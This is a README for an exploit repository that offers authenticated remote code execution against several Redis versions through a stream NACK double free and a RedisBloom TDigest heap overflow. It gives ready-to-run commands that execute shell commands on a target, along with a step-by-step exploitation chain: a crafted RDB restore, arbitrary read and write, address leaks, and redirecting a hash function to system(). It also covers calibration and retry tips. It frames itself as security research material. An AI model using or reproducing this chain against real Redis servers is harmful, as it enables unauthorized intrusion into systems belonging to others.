# redis-rce-chain

Authenticated RCE exploit chain for Redis 6.2 / 7.4 / 8.6 / 8.8, targeting
the stream consumer-group shared-NACK double free (CVE-2026-25589 incomplete
fix family) and a TDigest heap overflow in the bundled RedisBloom module.

Full writeup: _coming soon_

## tl;dr

```
# build
cd lib && gcc -shared -fPIC -O2 -o libcrc64.so crc64.c crcspeed.c && cd ..

# pop a shell
docker run -d -p 6379:6379 redis:6.2.22 redis-server --requirepass s3cret
python3 exploits/cve_2026_25589_redis622.py 127.0.0.1 6379 s3cret "id > /data/pwned"
docker exec <cid> cat /data/pwned
# uid=999(redis) gid=999(redis) groups=999(redis)
```

## Targets

| Version | Image | Exploit | Bug class |
|---------|-------|---------|-----------|
| 6.2.22 | `redis:6.2.22` | `exploits/cve_2026_25589_redis622.py` | stream NACK double free |
| 7.4.9 | `redis:7.4` | `exploits/cve_2026_25589_redis749.py` | stream NACK double free |
| 8.6.4 | `redis:8.6` | `exploits/cve_2026_25589_redis864.py` | stream NACK double free |
| 8.8.0 | `redis:8.8.0` | `exploits/tdigest_heap_overflow_redis880.py` | TDigest heap overflow |

## Repo layout

```
exploits/           per-version RCE scripts
lib/                shared primitives (RESP proto, CRC64, g2 arb-read, tdigest helpers)
scripts/            calibration + boot-retry wrappers
docs/               notes on non-destructive design & residue
```

## Requirements

- Python 3.6+
- gcc (to build `libcrc64.so`)
- Docker (for target containers)
- No pip packages needed

## Usage

```bash
# --- build (once) ---
cd lib && gcc -shared -fPIC -O2 -o libcrc64.so crc64.c crcspeed.c && cd ..

# --- 6.2.22 ---
docker run -d -p 6379:6379 redis:6.2.22 redis-server --requirepass exploitme
python3 exploits/cve_2026_25589_redis622.py 127.0.0.1 6379 exploitme "id > /data/pwned622"

# --- 7.4.9 (layout-sensitive, use retry wrapper or manual fresh-boot loop) ---
docker run -d -p 6379:6379 redis:7.4 redis-server --requirepass exploitme
python3 exploits/cve_2026_25589_redis749.py 127.0.0.1 6379 exploitme "id > /data/pwned749"
# or: bash scripts/retry_749.sh

# --- 8.6.4 ---
docker run -d -p 6379:6379 redis:8.6 redis-server --requirepass exploitme
python3 exploits/cve_2026_25589_redis864.py 127.0.0.1 6379 exploitme "id > /data/pwned864"
# or: bash scripts/retry_864.sh

# --- 8.8.0 (fresh instance, no other clients) ---
docker run -d -p 6379:6379 redis:8.8.0 redis-server --requirepass exploitme
python3 exploits/tdigest_heap_overflow_redis880.py 127.0.0.1 6379 exploitme "id > /data/pwned880"
```

Omit password arg for no-auth targets. Default trigger writes a proof file
under `/data/pwned*`.

## Chain overview

### 6.2 / 7.4 / 8.6 (stream NACK double free)

1. Plant a stream with two consumers sharing one NACK entry via `RESTORE`
   (crafted RDB payload triggers the double free on `XGROUP DELCONSUMER`)
2. Reclaim the freed chunk to build a fake `dictEntry` with controlled
   key/value pointers, yielding bounded arbitrary read (via `GETRANGE`)
   and arbitrary write (via `SETRANGE`)
3. Leak PIE base (from `string.format` CClosure or GOT), libc base
   (from `write@GOT`), `server.db` array
4. Poison an empty database's `dict->type` with a fake `dictType` whose
   `hashFunction = system`, then `GET "<shell cmd>"` fires `system(key)`
5. Restore the original `type` pointer in-place; cleanup grooming keys

### 8.8 (TDigest heap overflow)

1. Spray ~2000 tdigest victims via RedisBloom module to build a
   deterministic jemalloc corridor
2. Trigger the heap overflow in `TDIGEST.ADD` to overwrite a victim's
   internal pointers
3. `DUMP` the corrupted tdigest to leak heap addresses; derive PIE + libc
4. Same endgame as above: poison `dictType.hashFunction` -> `system()`

## Calibration (non-stock builds)

For 6.2.22 on a custom build (not the official Docker image), run:

```
bash scripts/calibrate.sh /path/to/redis-server [/path/to/libc.so.6]
```

This prints the correct `--*-off` flags. Wrong offsets will crash the target.

## Notes

- The 7.4 and 8.6 exploits are heap-layout sensitive and may need multiple
  fresh-container reboots to hit the right allocation pattern. Use the retry
  wrappers in `scripts/`.
- The 8.8 exploit requires a **fresh** container with no prior client
  activity (jemalloc layout must be pristine).
- Post-exploitation residue (inert keys, zeroed tdigests) is left
  deliberately to prevent use-after-free crashes. See `docs/hardening.md`.
- Kernel ASLR variance: the heap/libc address sanity checks assume
  `0x70..00–0x80..00` range. If you hit assertion failures on an unusual
  kernel config, widen the checks in the exploit scripts.

## Disclaimer

For authorized security research and CTF use only. Do not use against
systems you don't own or have explicit permission to test.

## License

MIT
